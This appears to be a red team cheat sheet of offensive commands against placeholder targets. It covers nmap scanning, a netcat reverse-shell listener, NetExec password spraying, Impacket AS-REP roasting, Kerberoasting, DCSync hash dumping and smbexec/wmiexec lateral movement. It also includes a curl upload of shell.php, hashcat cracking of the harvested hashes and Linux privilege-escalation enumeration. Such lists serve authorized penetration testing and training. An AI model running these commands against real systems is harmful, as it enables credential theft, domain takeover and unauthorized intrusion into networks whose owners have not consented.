# ⚔️ The Security Expert's Command Arsenal: Red Team Field Manual

A high-yield cheat sheet of essential, field-tested commands for reconnaissance, privilege escalation, Active Directory exploitation, and lateral movement.

---

## 1. Network Discovery & Host Scanning

### Nmap Fast & Stealth Profiles
```bash
# Fast SYN scan of top 100 ports with service versioning (no ping check)
nmap -Pn -sS -sV --top-ports 100 -T4 <TARGET_IP>

# Full TCP port scan with OS detection and default scripts
nmap -Pn -p- -sC -sV -T4 -oN full_scan.txt <TARGET_IP>

# Fast UDP service discovery (top common ports: DNS, SNMP, NTP, DHCP)
nmap -sU -Pn --top-ports 20 -T4 <TARGET_IP>

# Discover live hosts across subnet without port scanning
nmap -sn 172.20.20.0/24
```

### Netcat / Raw TCP Banner Grabbing
```bash
# Banner grabbing a specific port
nc -nv -w 2 <TARGET_IP> 21

# Quick local port listener for incoming reverse shells
nc -lvnp 4444
```

---

## 2. Active Directory Enumeration & Kerberos Attacks

### NetExec (The Modern CrackMapExec)
```bash
# Enumerate SMB shares and password policies anonymously
netexec smb <DC_IP> -u '' -p '' --shares --pass-pol

# Test valid user credentials across an entire subnet
netexec smb 172.20.20.0/24 -u 'jdoe' -p 'Summer2026!'

# Check for Local Admin Rights (Pwn3d!) across workstations
netexec smb 172.20.20.0/24 -u 'Administrator' -p 'P@ssw0rd123!'
```

### Impacket Suite (Active Directory Exploitation)
```bash
# AS-REP Roasting: Harvest hashes from accounts with 'No Pre-Auth' enabled
python3 -m impacket.examples.GetNPUsers '<DOMAIN>/' -usersfile userlist.txt -format hashcat -outputfile asrep.hashes -dc-ip <DC_IP> -no-pass

# Kerberoasting: Request service tickets for registered SPNs
python3 -m impacket.examples.GetUserSPNs '<DOMAIN>/<USER>:<PASS>' -request -dc-ip <DC_IP> -outputfile kerberoast.hashes

# DCSync: Remotely dump NTDS.dit password hashes using Domain Controller replication rights
python3 -m impacket.examples.secretsdump '<DOMAIN>/Administrator:<PASS>@<DC_IP>' -just-dc-ntlm

# Lateral Movement: Semi-interactive shell via SMB named pipes (No binary dropped to disk)
python3 -m impacket.examples.smbexec '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>'

# Remote command execution via WMI
python3 -m impacket.examples.wmiexec '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>' 'whoami'
```

---

## 3. Web Application & API Reconnaissance

### cURL for Security Testing
```bash
# Inspect all HTTP response headers including cookies and security headers
curl -I -k https://<TARGET_DOMAIN>/

# Test for command injection or arbitrary file upload
curl -s -X POST https://<TARGET>/api/upload -F 'file=@shell.php'

# Send custom headers (e.g. bypassing IP restrictions with X-Forwarded-For)
curl -H "X-Forwarded-For: 127.0.0.1" -H "User-Agent: PentestBot" https://<TARGET>/admin
```

---

## 4. Credential Cracking & Hash Identification

### Hashcat
```bash
# Identify hash format
hashid '$krb5asrep$23$...'

# Crack AS-REP Roast hashes (Mode 18200) using rockyou wordlist
hashcat -m 18200 -a 0 asrep.hashes /usr/share/wordlists/rockyou.txt

# Crack Kerberoast TGS hashes (Mode 13100)
hashcat -m 13100 -a 0 kerberoast.hashes /usr/share/wordlists/rockyou.txt

# Crack NTLM hashes (Mode 1000)
hashcat -m 1000 -a 0 ntlm.hashes /usr/share/wordlists/rockyou.txt
```

---

## 5. Linux Privilege Escalation & Post-Exploitation

```bash
# Find files with SUID bit set owned by root
find / -perm -u=s -type f 2>/dev/null

# Check current user sudo privileges without password
sudo -l

# Look for world-writable configuration files
find /etc -maxdepth 2 -writable -type f 2>/dev/null

# Inspect active listening sockets and associated process IDs
ss -tulnp
```
